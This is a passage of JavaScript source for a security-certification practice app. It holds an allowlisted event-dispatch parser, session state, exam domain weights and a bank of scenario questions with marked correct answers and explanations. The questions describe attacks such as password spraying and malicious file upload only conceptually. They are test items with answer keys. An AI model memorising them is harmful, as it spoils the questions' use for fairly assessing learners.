// ============================================================
// SAFE EVENT DISPATCH (CSP: no inline handlers, no eval)
// Markup uses data-on-click="fn('a',1,this.value)" etc. A tiny parser
// reads the call list and runs only functions named in ACTIONS.
// ============================================================
const ACTIONS=new Set(('applyExamLayout backToDashboardFromReview backToReviewGrid closeExamReview closeExamSheet closeModal '+
 'closeSettingsLayer cloudConnect cloudDisconnect cloudForget cloudSyncNow copySyncKey discardAttemptNow dismissFocusNotice '+
 'eraseHistory everMissed exitReviewMode exportProgress filterLogs go jumpFromReview launchDomainExam launchPbqFamily '+
 'launchSY801 launchSession leaveExamSaved maskField missedLastTime navMenu newExamFromReview nextClick openExamReview '+
 'openExamSheet openLeaveConfirm openSettingsLayer prevClick refDeal refFlip refFlipKey refSearch refSection refStep '+
 'refToggleMode renderExamReview resumeAttemptNow resumeFromModal retakeExam retestIds revealField reviewNext reviewOrGrid '+
 'reviewPrev route setExamLayout setPref setPrefBool setTheme showReview showScreen startPendingLaunch submitExam '+
 'toggleDrawer toggleExamMeta toggleFlag toggleFullscreen togglePause triggerEndExam updateACL updateLogAns '+
 'updateVulnRemediation weakestTwenty launchWeakSpot launchDueReview setExamDate skipToMain setNavFilter openKeys continueStudy setBriefTiming startBriefed cancelBrief clearHighlights').split(' '));
const _ACT_CACHE=new Map();
function _parseActions(src){
  if(_ACT_CACHE.has(src)) return _ACT_CACHE.get(src);
  let i=0;
  const err=m=>{throw new Error('action parse: '+m+' at '+i+' in '+src);};
  const ws=()=>{while(i<src.length&&/\s/.test(src[i]))i++;};
  const eat=c=>{ws();if(src[i]!==c)err('expected '+c);i++;};
  const ident=()=>{ws();const m=/^[A-Za-z_$][\w$]*/.exec(src.slice(i));if(!m)err('identifier');i+=m[0].length;return m[0];};
  const str=()=>{const q=src[i++];let out='';
    while(i<src.length&&src[i]!==q){ if(src[i]==='\\'){i++;const c=src[i++];out+=({n:'\n',t:'\t'})[c]||c;} else out+=src[i++]; }
    if(src[i]!==q)err('unterminated string');i++;return out;};
  function expr(){ ws(); const c=src[i];
    if(c==="'"||c==='"') return {k:'lit',v:str()};
    if(c==='-'||/[0-9]/.test(c)){const m=/^-?\d+(\.\d+)?/.exec(src.slice(i));if(!m)err('number');i+=m[0].length;return {k:'lit',v:+m[0]};}
    if(c==='{'){i++;const props=[];ws();
      while(src[i]!=='}'){ws();const key=(src[i]==="'"||src[i]==='"')?str():ident();eat(':');props.push([key,expr()]);ws();if(src[i]===',')i++;ws();}
      i++;return {k:'obj',props};}
    if(c==='['){i++;const items=[];ws();
      while(src[i]!==']'){items.push(expr());ws();if(src[i]===',')i++;ws();}
      i++;return {k:'arr',items};}
    const id=ident();
    if(id==='true'||id==='false') return {k:'lit',v:id==='true'};
    if(id==='null') return {k:'lit',v:null};
    if(id==='this'||id==='event'){const path=[];ws();while(src[i]==='.'){i++;path.push(ident());ws();}
      if(path.some(p=>p==='__proto__'||p==='constructor'||p==='prototype'))err('path');return {k:id,path};}
    ws(); if(src[i]==='(') return call(id);
    err('unknown name '+id);
  }
  function call(name){ if(!ACTIONS.has(name))err('not allowed: '+name); eat('('); const args=[]; ws();
    while(src[i]!==')'){args.push(expr());ws();if(src[i]===',')i++;else if(src[i]!==')')err('expected , or )');ws();}
    i++; return {k:'call',name,args}; }
  const prog=[];
  ws();
  while(i<src.length){ prog.push(call(ident())); ws(); if(src[i]===';'){i++;ws();} else if(i<src.length) err('expected ;'); }
  _ACT_CACHE.set(src,prog); return prog;
}
function _evalAct(n,el,ev){
  switch(n.k){
    case 'lit': return n.v;
    case 'obj': {const o={};n.props.forEach(([k,v])=>{if(k!=='__proto__')o[k]=_evalAct(v,el,ev);});return o;}
    case 'arr': return n.items.map(x=>_evalAct(x,el,ev));
    case 'this': case 'event': return n.path.reduce((o,p)=>o==null?o:o[p], n.k==='this'?el:ev);
    case 'call': { const f=window[n.name]; if(typeof f!=='function') throw new Error('missing action '+n.name);
      return f.apply(el,n.args.map(a=>_evalAct(a,el,ev))); }
  }
}
function runActions(src,el,ev){ _parseActions(src).forEach(n=>_evalAct(n,el,ev)); }
(function(){
  const map={click:'click',change:'change',input:'input',keydown:'keydown',focusin:'focus',focusout:'blur'};
  Object.keys(map).forEach(type=>{
    const attr='data-on-'+map[type];
    document.addEventListener(type,ev=>{
      let el=ev.target&&ev.target.nodeType===1?ev.target:ev.target&&ev.target.parentElement;
      if(type==='focusin'||type==='focusout'){ if(el&&el.hasAttribute&&el.hasAttribute(attr)) try{runActions(el.getAttribute(attr),el,ev);}catch(e){console.error(e);} return; }
      for(;el&&el!==document;el=el.parentElement){
        if(!el.hasAttribute(attr)) continue;
        if(el.disabled) continue;
        try{ runActions(el.getAttribute(attr),el,ev); }catch(e){ console.error(e); }
        if(ev.cancelBubble) break;
      }
    });
  });
})();
function go(hash){ location.hash=hash; }
function skipToMain(){
  const scr=document.querySelector('.screen.active'); if(!scr)return;
  const t=scr.querySelector('h1,[tabindex="-1"]')||scr.querySelector('#content-area .q-stem');
  if(t){ if(!t.hasAttribute('tabindex'))t.setAttribute('tabindex','-1'); t.focus(); }
}
// Screen-reader time announcements: every 5 minutes, then every minute in the last 5.
function _announceTime(t){
  if(!(t>0)||t%60!==0)return; const m=t/60;
  if(m%5===0||m<=5){ const el=document.getElementById('timer-sr'); if(el)el.textContent=`${m} minute${m===1?'':'s'} remaining`; }
}
function navMenu(op){ const n=document.getElementById('app-nav'); if(n) n.classList[op==='open'?'add':op==='close'?'remove':'toggle']('open'); }
function refFlipKey(ev){ if(ev.key===' '||ev.key==='Enter'){ ev.preventDefault(); refFlip(); } }
function revealField(el){ el.type='text'; el.select(); }
function maskField(el){ el.type='password'; }
function eraseHistory(){ if(confirm('Erase all attempt history and mastery stats?')){ _saveJson(ATTEMPTS_KEY,[]); _saveJson(STATS_KEY,{}); refreshSettingsUI(); } }
function setExamLayout(v){ PREFS.examLayout=v; savePrefs(); applyExamLayout(); refreshSettingsUI(); }

// ============================================================
// STATE
// ============================================================
const S = {
  mode: 'exam',
  questions: [],
  currentIdx: 0,
  answers: {},       // qid → answer
  flags: new Set(),
  timeRemaining: 5400,
  timerHandle: null,
  startTime: null,
  endTime: null,
  showExplanations: false,
  studyCount: 20,
  studyDomain: 'all',
  pdfText: '',
  candidate: '',
  sessionHistory: [],  // track wrong answers for weak-domain filter
  timeWarnShown: false,
  pausedMs: 0,
  pauseStart: null,
  hintUsed: new Set(),
  reviewMode: false,
  reviewPhase: false,
  reviewFilter: 'all',
  revFilter: 'all',
  examVariant: 1,
  sessionLabel: null,
  launchOpts: null,
  timeLimit: null,
  _scrollTop: false,
  examTrack: '701',
  sy801Tag: null,
};

// ============================================================
// DOMAIN DATA
// ============================================================
const DOMAINS = {
  '1.0': 'General Security Concepts',
  '2.0': 'Threats, Vulnerabilities & Mitigations',
  '3.0': 'Security Architecture',
  '4.0': 'Security Operations',
  '5.0': 'Security Program Management & Oversight',
};
const DOMAIN_WEIGHTS = { '1.0':12, '2.0':22, '3.0':18, '4.0':28, '5.0':20 };

// ============================================================
// SEED QUESTION BANK (hardcoded for immediate use)
// Extended from v1 with new question formats
// ============================================================
const SEED_V1 = [
// -- DOMAIN 1 --
{id:"s001",type:"mcq-single",domain:"1.0",obj:"1.2",
 stem:"A healthcare organisation moving to the cloud must keep patient records reachable by clinical systems but completely isolated from billing systems, and both must stay in one virtual network. Which control satisfies BOTH requirements?",
 options:[
   {id:"A",text:"Micro-segmentation with least-privilege security group and network ACL rules between subnets",correct:true},
   {id:"B",text:"A web application firewall in front of the patient-record database"},
   {id:"C",text:"Encryption of patient records at rest with customer-managed keys"},
   {id:"D",text:"Audit logging of every cross-department access attempt"},
 ],
 explanation:"Micro-segmentation enforces isolation between workloads inside the same virtual network. A WAF filters web attacks, encryption at rest protects stored data, and logging only detects access after it happens.",
 reference:"Objective 1.2 - Zero trust and segmentation"},

{id:"s002",type:"mcq-multi",domain:"1.0",obj:"1.4",selectCount:2,
 stem:"A security engineer is configuring certificates and TLS for an internal CA. The design must support OCSP stapling and must avoid deprecated algorithms. **SELECT TWO.** Which configurations meet these requirements?",
 options:[
   {id:"A",text:"RSA-2048 with SHA-1 for certificate signing"},
   {id:"B",text:"ECDSA with SHA-256 for certificate signing",correct:true},
   {id:"C",text:"OCSP stapling enabled on the TLS endpoint",correct:true},
   {id:"D",text:"TLS 1.1 with AES-128-CBC for transport"},
   {id:"E",text:"RSA-4096 with MD5 for certificate signing"},
 ],
 explanation:"ECDSA with SHA-256 is a current signing choice and OCSP stapling meets the revocation requirement. SHA-1 and MD5 are deprecated for signatures, and TLS 1.1 is deprecated.",
 reference:"Objective 1.4 - Certificates, hashing and revocation"},

{id:'s003',type:'mcq-single',domain:'1.0',obj:'1.1',
 stem:'After correlating alerts across three SIEM sources, the analyst determines that a critical server was compromised via a legitimate admin account. The incident was detected only because a SOC rule flagged an unusual login time — 3:17 AM on a Sunday. The security control that triggered this alert is BEST classified as:',
 options:[
   {id:'A',text:'Preventive technical control'},
   {id:'B',text:'Corrective operational control'},
   {id:'C',text:'Detective technical control',correct:true},
   {id:'D',text:'Deterrent managerial control'},
 ],
 explanation:'A SIEM rule that identifies anomalous patterns (time-of-day) and generates an alert is a detective technical control — it identifies an incident after it occurs using automated analysis. Preventive controls block. Corrective controls restore. Deterrent controls discourage.',
 whyWrong:{A:'Preventive controls block actions before they occur; this rule detected an event that had already happened',B:'Corrective controls restore systems after an incident — not applicable to an alert rule that simply identifies a problem',D:'Deterrent controls are aimed at discouraging attackers (like warning banners) and require human awareness to function'},
 reference:'Objective 1.1 — Security Controls'},

// -- DOMAIN 2 --
{id:"s004",type:"mcq-single",domain:"2.0",obj:"2.4",
 stem:"A proxy log shows a workstation making HTTPS requests to the same unfamiliar domain every 300 seconds, each about 1 KB, around the clock, including weekends. Which activity is MOST likely?",
 options:[
   {id:"A",text:"Command-and-control beaconing from malware",correct:true},
   {id:"B",text:"Normal software update checks"},
   {id:"C",text:"A distributed denial-of-service attack"},
   {id:"D",text:"Credential stuffing against the proxy"},
 ],
 explanation:"Small, fixed-size requests at a regular interval to an unfamiliar domain, day and night, are classic C2 beaconing. Update checks go to known vendor domains, a DDoS involves many sources and high volume, and credential stuffing shows failed logins.",
 reference:"Objective 2.4 - Indicators of malicious activity"},

{id:"s005",type:"mcq-single",domain:"2.0",obj:"2.4",
 stem:"A ticket shows repeated 401 errors from one external IP address against the company's cloud identity portal: 847 different usernames over four hours, each tried with only one password, \"Summer2024!\". Which attack is this?",
 options:[
   {id:"A",text:"Password spraying",correct:true},
   {id:"B",text:"Credential stuffing"},
   {id:"C",text:"Brute force against a single account"},
   {id:"D",text:"Pass-the-hash"},
 ],
 explanation:"One common password tried across many accounts, slowly enough to avoid lockouts, is password spraying. Credential stuffing replays leaked username/password pairs, brute force targets one account with many passwords, and pass-the-hash reuses captured hashes.",
 reference:"Objective 2.4 - Password attacks"},

{id:'s006',type:'mcq-single',domain:'2.0',obj:'2.3',
 stem:'A penetration tester uploads a file named "shell.php" to an image upload feature on a web application. The application stores files in a publicly accessible directory and does not validate file extensions server-side. The tester then browses to the uploaded file\'s URL and achieves remote code execution. This vulnerability is BEST classified as:',
 options:[
   {id:'A',text:'SQL Injection — the database accepted unsanitized user input'},
   {id:'B',text:'Unrestricted File Upload leading to Remote Code Execution',correct:true},
   {id:'C',text:'Path traversal — the tester navigated outside the intended directory'},
   {id:'D',text:'Cross-Site Scripting (XSS) — malicious code executes in a user\'s browser'},
 ],
 explanation:'Unrestricted file upload allows uploading of executable files (PHP, ASP, etc.) without proper validation. When the web server executes the uploaded script via HTTP request, RCE is achieved. This is a distinct OWASP finding — not SQLi, path traversal, or XSS, each of which have different attack vectors and conditions.',
 whyWrong:{A:'SQL injection exploits insufficient input sanitization in database queries — no database interaction is described here; this is a file system and web server issue',C:'Path traversal exploits improper file path sanitization to navigate directories — the tester accessed the file at its known public URL, which is normal behavior',D:'XSS injects scripts that execute in victim browsers — the RCE here executes on the server, not in a client browser'},
 reference:'Objective 2.3 — Vulnerability Types'},

{id:'s007',type:'mcq-single',domain:'2.0',obj:'2.1',
 stem:'An organization discovers that an adversary group has maintained persistent access to their OT/SCADA network for 14 months, exfiltrating engineering schematics and mapping industrial control system topologies. The adversary used custom malware, zero-day exploits, and showed no interest in financial data. This threat profile is MOST consistent with:',
 options:[
   {id:'A',text:'Organized cybercrime syndicate seeking intellectual property to sell'},
   {id:'B',text:'Hacktivist collective with a political grievance against the organization'},
   {id:'C',text:'Nation-state Advanced Persistent Threat (APT) with a strategic intelligence objective',correct:true},
   {id:'D',text:'Disgruntled insider with detailed knowledge of the OT environment'},
 ],
 explanation:'Nation-state APTs are characterized by: long dwell times (14 months), targeting of critical infrastructure/OT, use of custom malware and zero-days, strategic (non-financial) objectives (ICS topology mapping), and significant operational resources. No other threat actor class exhibits all these attributes simultaneously.',
 whyWrong:{A:'Cybercrime syndicates are primarily financially motivated and would target financial data, PII, or deploy ransomware rather than map OT topologies for 14 months',B:'Hacktivists conduct public, attention-seeking attacks (defacement, DDoS) with ideological messaging — they lack resources for custom zero-days and extended covert access',D:'An insider would not require 14 months to map a network they already have access to; insider threats typically act more quickly and lack the capability to develop zero-day exploits'},
 reference:'Objective 2.1 — Threat Actors and Motivations'},

// -- DOMAIN 3 --
{id:'s008',type:'mcq-single',domain:'3.0',obj:'3.1',
 stem:'A cloud architect must let development teams deploy code without any access to production data, which includes PII. A shared CI/CD pipeline must serve both environments. Which design BEST enforces this separation using least privilege?',
 options:[
   {id:'A',text:'Place all environments in one virtual network and separate dev and prod with role-based permissions'},
   {id:'B',text:'Separate cloud accounts for dev and prod plus a shared-services account, with organization-level guardrail policies',correct:true},
   {id:'C',text:'Keep one account but encrypt production PII with a key that developer roles cannot use'},
   {id:'D',text:'Peer the dev and prod networks and use security group rules to block direct database access'},
 ],
 explanation:'Separate accounts (subscriptions/projects) give the strongest isolation boundary, and organization-level guardrail policies stop developer identities from reaching production even if an IAM policy is misconfigured. Single-account designs rely entirely on permission policies. Encryption protects confidentiality but not the wider access boundary.',
 whyWrong:{A:'Role-based permissions in one shared environment can be misconfigured or escalated; an account boundary is a stronger isolation primitive',C:'Encryption stops developers reading the data, but in a shared account they could still see metadata, change resources or escalate privileges',D:'Peered networks with security groups still share trust and rely on rule accuracy; one bad rule exposes production'},
 reference:'Objective 3.1 — Security Architecture Models'},

{id:'s009',type:'mcq-single',domain:'3.0',obj:'3.4',
 stem:'After a ransomware attack encrypts all VMs in a primary data center, the organization discovers their backup strategy was: nightly incremental backups to a NAS device on the same network segment. The NAS was also encrypted. Which backup architecture change would MOST directly prevent this scenario from recurring?',
 options:[
   {id:'A',text:'Increase backup frequency to hourly incrementals on the same NAS'},
   {id:'B',text:'Implement the 3-2-1 backup rule: 3 copies, 2 different media types, 1 offsite/air-gapped copy',correct:true},
   {id:'C',text:'Encrypt backup data before writing to the NAS to prevent ransomware from reading the data'},
   {id:'D',text:'Deploy an agent-based backup solution that uses VSS snapshots for faster recovery'},
 ],
 explanation:'The 3-2-1 rule specifically addresses the scenario: having 1 offsite or air-gapped copy ensures ransomware on the primary network cannot reach backups. Increasing frequency on the same vulnerable NAS repeats the failure. Encrypting backups prevents reading but ransomware still overwrites/encrypts the files. VSS snapshots improve RTO but do not address the backup isolation problem.',
 whyWrong:{A:'Increasing frequency on the same network-accessible NAS does not address the root cause — the backup was reachable from the same network segment as the ransomware',C:'Encrypting backup data protects confidentiality, but ransomware encrypts (overwrites) files regardless of whether they are already encrypted; the files are still destroyed',D:'VSS snapshots improve recovery speed and granularity but are stored on the same infrastructure; ransomware targeting VSS shadow copies is well-documented (vssadmin delete)'},
 reference:'Objective 3.4 — Resilience and Recovery'},

// -- DOMAIN 4 --
{id:"s010",type:"mcq-single",domain:"4.0",obj:"4.9",
 stem:"An investigator reviews a laptop where a malicious Word macro launched PowerShell, which ran entirely in memory and wrote no executable to disk. Which data source gives the MOST direct evidence of what the script did?",
 options:[
   {id:"A",text:"PowerShell script-block and command logging from the endpoint",correct:true},
   {id:"B",text:"A list of recently installed applications"},
   {id:"C",text:"The disk's file allocation records for new executables"},
   {id:"D",text:"Firewall logs from the perimeter"},
 ],
 explanation:"For fileless attacks, script logging records the commands that actually ran. No executable was written, so file records and installed-application lists show little, and perimeter firewall logs only show connections.",
 reference:"Objective 4.9 - Data sources for investigations"},

{id:"s011",type:"mcq-single",domain:"4.0",obj:"4.1",
 stem:"An emergency patch for a critical flaw in the identity provider must be applied within four hours without breaking single sign-on for 12,000 staff during business hours. Two identity nodes run behind a load balancer. Which approach causes the LEAST disruption?",
 options:[
   {id:"A",text:"Patch the standby node, fail traffic over to it, then patch the original node",correct:true},
   {id:"B",text:"Patch both nodes at the same time and watch for errors"},
   {id:"C",text:"Wait for the weekend maintenance window"},
   {id:"D",text:"Add a WAF rule and postpone the patch indefinitely"},
 ],
 explanation:"Patching one node while the other serves traffic, then failing over, keeps the service available and meets the deadline. Patching both at once risks an outage, waiting misses the four-hour requirement, and indefinite deferral leaves the flaw open.",
 reference:"Objective 4.1 - Patching and availability"},

{id:'s012',type:'mcq-multi',domain:'4.0',obj:'4.2',selectCount:2,
 stem:'A SOC analyst receives an alert from the EDR platform: a LSASS process memory dump was attempted via a non-standard path. Simultaneously, the SIEM shows successful login from the same host to three internal servers using a domain admin account that has not been used in 47 days. Select TWO immediate actions that BEST address this situation.',
 options:[
   {id:'A',text:'Reset the password of the domain admin account and disable it pending investigation',correct:true},
   {id:'B',text:'Isolate the affected host from the network immediately to contain lateral movement',correct:true},
   {id:'C',text:'Run a full antivirus scan on all servers accessed by the domain admin account'},
   {id:'D',text:'Delete the LSASS memory dump file from the compromised host'},
   {id:'E',text:'Wait for the EDR alert to auto-resolve before taking containment action'},
 ],
 explanation:'LSASS dump + dormant domain admin lateral movement indicates an active credential theft attack. Isolating the host contains further lateral movement immediately. Disabling/resetting the domain admin stops the attacker from using the stolen credential. AV scans are slower, potentially tip off attackers, and may miss memory-resident malware. Deleting the dump destroys forensic evidence. Never wait on auto-resolve for a live incident.',
 whyWrong:{C:'A full AV scan is slow, may miss fileless/memory-resident malware, and alerts the attacker; containment takes priority over scanning in an active credential theft scenario',D:'Deleting the LSASS dump destroys critical forensic evidence needed to understand the full scope of credential theft; evidence preservation takes precedence',E:'Auto-resolution of EDR alerts should never be a response strategy for indicators of active credential theft and lateral movement; immediate human intervention is required'},
 reference:'Objective 4.2 — Alert and Monitoring | Objective 4.3 — Incident Response'},

// -- DOMAIN 5 --
{id:"s013",type:"mcq-single",domain:"5.0",obj:"5.4",
 stem:"A European retailer suffers a breach exposing customers' personal data. Its lawyer reminds the board that the supervisory authority must be told without undue delay. Which deadline applies under GDPR where feasible?",
 options:[
   {id:"A",text:"72 hours after becoming aware of the breach",correct:true},
   {id:"B",text:"24 hours after the breach occurred"},
   {id:"C",text:"30 days after the investigation ends"},
   {id:"D",text:"Only if customers complain"},
 ],
 explanation:"GDPR requires notifying the supervisory authority within 72 hours of becoming aware of a personal data breach, where feasible. The other options do not match the regulation.",
 reference:"Objective 5.4 - Compliance and privacy"},

{id:"s014",type:"mcq-single",domain:"5.0",obj:"5.1",
 stem:"A company documents that all servers must run a specific hardened configuration and is audited against those exact settings each quarter. Which governance element is being audited?",
 options:[
   {id:"A",text:"A configuration baseline",correct:true},
   {id:"B",text:"A guideline"},
   {id:"C",text:"An acceptable use policy"},
   {id:"D",text:"A business impact analysis"},
 ],
 explanation:"A baseline defines the approved configuration values that systems are measured against. Guidelines are recommendations, an AUP governs user behaviour, and a BIA assesses the impact of outages.",
 reference:"Objective 5.1 - Standards and baselines"},

{id:'s015',type:'mcq-single',domain:'5.0',obj:'5.3',
 stem:'An organization is evaluating a SaaS vendor that will process tier-1 customer PII. The procurement team reviews the vendor\'s SOC 2 Type II report from 18 months ago and a vendor questionnaire completed by the vendor\'s sales team. The CISO flags this as insufficient. Which additional due diligence actions would MOST strengthen the third-party risk assessment?',
 options:[
   {id:'A',text:'Require the vendor to complete a more detailed questionnaire with specific PII handling procedures'},
   {id:'B',text:'Obtain the vendor\'s current penetration test report and confirm right-to-audit clauses in the contract',correct:true},
   {id:'C',text:'Add indemnification clauses to the contract in case of a data breach'},
   {id:'D',text:'Verify the vendor is SOC 2 certified by searching their name in a public registry'},
 ],
 explanation:'An 18-month-old SOC 2 report is stale and may not reflect current controls. A current pen test report provides evidence of tested security posture. Right-to-audit clauses allow the organization to independently verify controls over the contract term. A vendor-completed questionnaire lacks independence. Indemnification addresses liability but not control assurance. SOC 2 is not publicly registered.',
 whyWrong:{A:'A more detailed questionnaire completed by the vendor\'s own sales team still lacks independence — the vendor self-reports without third-party verification, which is the core problem with the current assessment',C:'Indemnification clauses transfer financial liability after a breach occurs but do not reduce the probability of a breach; they provide no assurance about the vendor\'s actual security controls',D:'SOC 2 is not a publicly registered certification; there is no public registry to verify it, and even a current SOC 2 report alone would not address the security-specific questions a pen test would'},
 reference:'Objective 5.3 — Third-Party Risk Management'},
];

// ============================================================
// PBQ SEED DATA
// ============================================================
// BULK MCQ BANK (255 scenarios, ported from MCQ-X bank)
const BULK_MCQS = [{"id":"r000","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A payroll file is transferred nightly to the bank. Finance wants assurance that no one changed any amounts between export and upload, and is not concerned about who can read the file. Which security goal is the priority?","options":[{"id":"A","text":"Confidentiality","correct":false},{"id":"B","text":"Availability","correct":false},{"id":"C","text":"Integrity","correct":true},{"id":"D","text":"Non-repudiation","correct":false}],"explanation":"Integrity ensures data has not been altered during storage or transmission.","reference":"Objective 1.2"},{"id":"r001","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"Developers keep overwriting each other's firewall automation scripts and cannot tell which revision is running in production. The change board wants every edit tracked with an author and the ability to roll back. Which change management practice addresses this?","options":[{"id":"A","text":"Backout plan","correct":false},{"id":"B","text":"Stakeholder analysis","correct":false},{"id":"C","text":"Version control","correct":true},{"id":"D","text":"Standard operating procedures","correct":false}],"explanation":"Git is the most widely used version control system for tracking code changes.","reference":"Objective 1.3"},{"id":"r002","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"A change ticket to upgrade the core database is ready for approval. The approver asks what the team will do to return to the previous state if the upgrade corrupts data during the window. Which document is missing?","options":[{"id":"A","text":"Impact analysis","correct":false},{"id":"B","text":"Regression test","correct":false},{"id":"C","text":"Maintenance window","correct":false},{"id":"D","text":"Backout plan","correct":true}],"explanation":"A backout plan documents steps to reverse a change if it fails.","reference":"Objective 1.3"},{"id":"r003","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"An auditor is classifying the controls in place at a hospital. A SIEM collects and reviews authentication logs from every server automatically. In which control category should the auditor record the SIEM log review?","options":[{"id":"A","text":"Technical","correct":true},{"id":"B","text":"Managerial","correct":false},{"id":"C","text":"Operational","correct":false},{"id":"D","text":"Physical","correct":false}],"explanation":"Log monitoring is implemented using automated systems, making it a technical control.","reference":"Objective 1.1"},{"id":"r004","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A DLP agent inspects outbound email and stops any message containing card numbers before it leaves the mail server. The sender sees a notice explaining why the email was held. Which control type does this DLP rule represent?","options":[{"id":"A","text":"Preventive","correct":true},{"id":"B","text":"Managerial","correct":false},{"id":"C","text":"Detective","correct":false},{"id":"D","text":"Corrective","correct":false}],"explanation":"DLP that blocks or flags emails before sending is a preventive control.","reference":"Objective 1.1"},{"id":"r005","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"After a phishing campaign, investigators found the stolen VPN credentials gave the attacker broad access to internal systems. The CISO wants each request re-verified so one stolen credential cannot reach everything. Which approach BEST limits this?","options":[{"id":"A","text":"Single sign-on","correct":false},{"id":"B","text":"Federation","correct":false},{"id":"C","text":"Zero trust","correct":true},{"id":"D","text":"Multifactor authentication","correct":false}],"explanation":"Zero trust reduces scope by requiring continuous verification regardless of location.","reference":"Objective 1.2"},{"id":"r006","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A retailer must remove real account numbers from its analytics database, but every table that references an account must still join correctly. The original values must be recoverable only through a secured lookup service. Which technique BEST meets this?","options":[{"id":"A","text":"Tokenization","correct":true},{"id":"B","text":"Encryption","correct":false},{"id":"C","text":"Data masking","correct":false},{"id":"D","text":"Data randomization","correct":false}],"explanation":"Tokenization replaces sensitive data with non-sensitive tokens maintaining referential integrity.","reference":"Objective 1.4"},{"id":"r007","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"An internal audit found that one accounts-payable clerk can create a vendor, enter an invoice and release payment without anyone else involved. Which principle should be applied to correct this?","options":[{"id":"A","text":"Least privilege","correct":false},{"id":"B","text":"Need to know","correct":false},{"id":"C","text":"Separation of duties","correct":true},{"id":"D","text":"Job rotation","correct":false}],"explanation":"Separation of duties prevents fraud by requiring multiple people for critical tasks.","reference":"Objective 1.2"},{"id":"r008","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A breach exposed a database of user password hashes. The developers want future hashes to require far more computation per guess, so offline cracking of weak passwords becomes impractically slow. Which technique should they apply?","options":[{"id":"A","text":"Master keying","correct":false},{"id":"B","text":"Key stretching","correct":true},{"id":"C","text":"Key rotation","correct":false},{"id":"D","text":"Passphrase armoring","correct":false}],"explanation":"Key stretching (PBKDF2, bcrypt) makes brute-force slower by applying computationally intensive functions.","reference":"Objective 1.4"},{"id":"r009","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A logistics firm is choosing a ledger for tamper-evident shipment records that all partners can read but none can quietly alter. Which pair of properties makes blockchain the BEST fit for this scenario?","options":[{"id":"A","text":"Shared and immutable","correct":true},{"id":"B","text":"Immutable and nontransferable","correct":false},{"id":"C","text":"Shared and modifiable by majority vote","correct":false},{"id":"D","text":"Unique to each participant","correct":false}],"explanation":"A shared, immutable ledger lets every partner read the same history while preventing silent edits.","reference":"Objective 1.4"},{"id":"r010","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A laptop fleet must store disk encryption keys in hardware bound to each motherboard so a removed drive cannot be read in another machine. Which component provides this capability?","options":[{"id":"A","text":"Trusted Platform Module (TPM)","correct":true},{"id":"B","text":"Baseboard management controller","correct":false},{"id":"C","text":"UEFI firmware setting","correct":false},{"id":"D","text":"Self-encrypting drive controller only","correct":false}],"explanation":"A TPM is a motherboard chip that generates and seals keys to the platform, so BitLocker keys cannot be used if the drive moves to another machine.","reference":"Objective 1.4"},{"id":"r011","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A consultant reviews a design that relies only on a perimeter firewall. They recommend adding endpoint EDR, MFA, network segmentation and DLP so that if one control fails others still protect the data. Which concept is being recommended?","options":[{"id":"A","text":"Using the strongest single control","correct":false},{"id":"B","text":"Focusing on perimeter security","correct":false},{"id":"C","text":"Layering multiple security controls","correct":true},{"id":"D","text":"Security through obscurity","correct":false}],"explanation":"Defense in depth layers multiple controls so if one fails, others still protect.","reference":"Objective 1.2"},{"id":"r012","type":"mcq-single","domain":"1.0","obj":"1.2","stem":"A company is retiring its VPN. Under the new model, every request to an internal application is authenticated and authorized on its own, whether the user is in the office or at home, and no network location is trusted by default. Which model is this?","options":[{"id":"A","text":"Defense in depth","correct":false},{"id":"B","text":"Implicit trust","correct":false},{"id":"C","text":"Need to know","correct":false},{"id":"D","text":"Zero trust","correct":true}],"explanation":"Zero trust assumes breach and requires verification for every access request.","reference":"Objective 1.2"},{"id":"r013","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"Two years after go-live, web servers built from the same image now run different services and registry settings, and no one can explain why. The team adopts configuration management with approved baselines. What is this practice designed to prevent?","options":[{"id":"A","text":"Unauthorized physical removal of servers from the rack","correct":false},{"id":"B","text":"Configuration drift and unauthorized changes","correct":true},{"id":"C","text":"Users being manipulated into revealing credentials","correct":false},{"id":"D","text":"Data loss when a storage array fails without backups","correct":false}],"explanation":"Configuration management maintains consistent settings and prevents unauthorized changes.","reference":"Objective 1.3"},{"id":"r014","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"Alice sends Bob a file encrypted with Bob's public key so that only Bob can read it. Which key will Bob use to decrypt the file?","options":[{"id":"A","text":"Recipient's public key","correct":false},{"id":"B","text":"Sender's private key","correct":false},{"id":"C","text":"Sender's public key","correct":false},{"id":"D","text":"Recipient's private key","correct":true}],"explanation":"The recipient's private key decrypts data encrypted with the recipient's public key.","reference":"Objective 1.4"},{"id":"r015","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"During onboarding, every employee must read and sign a document stating that personal cloud storage may not be used for company data. What type of control is this signed policy?","options":[{"id":"A","text":"Corrective","correct":false},{"id":"B","text":"Detective","correct":false},{"id":"C","text":"Preventive","correct":false},{"id":"D","text":"Directive","correct":true}],"explanation":"Policies and procedures are directive controls — they guide behavior through rules.","reference":"Objective 1.1"},{"id":"r016","type":"mcq-single","domain":"1.0","obj":"1.1","stem":"A scan flags a critical flaw in a lab controller whose vendor went out of business, so no patch will ever be released. The admin places it behind a dedicated firewall that allows only one management workstation. Which control type is the firewall in this case?","options":[{"id":"A","text":"Directive","correct":false},{"id":"B","text":"Detective","correct":false},{"id":"C","text":"Procedural","correct":false},{"id":"D","text":"Compensating","correct":true}],"explanation":"A compensating control is an alternative measure when the primary control cannot be implemented.","reference":"Objective 1.1"},{"id":"r017","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"Two branch routers protect a tunnel with AES, and both sides are configured with the identical pre-shared secret value used to encrypt and decrypt traffic. Which type of encryption is in use?","options":[{"id":"A","text":"Symmetric encryption","correct":true},{"id":"B","text":"Shared hashing","correct":false},{"id":"C","text":"Asymmetric encryption","correct":false},{"id":"D","text":"Universal encryption","correct":false}],"explanation":"Symmetric encryption uses the same key for both encryption and decryption.","reference":"Objective 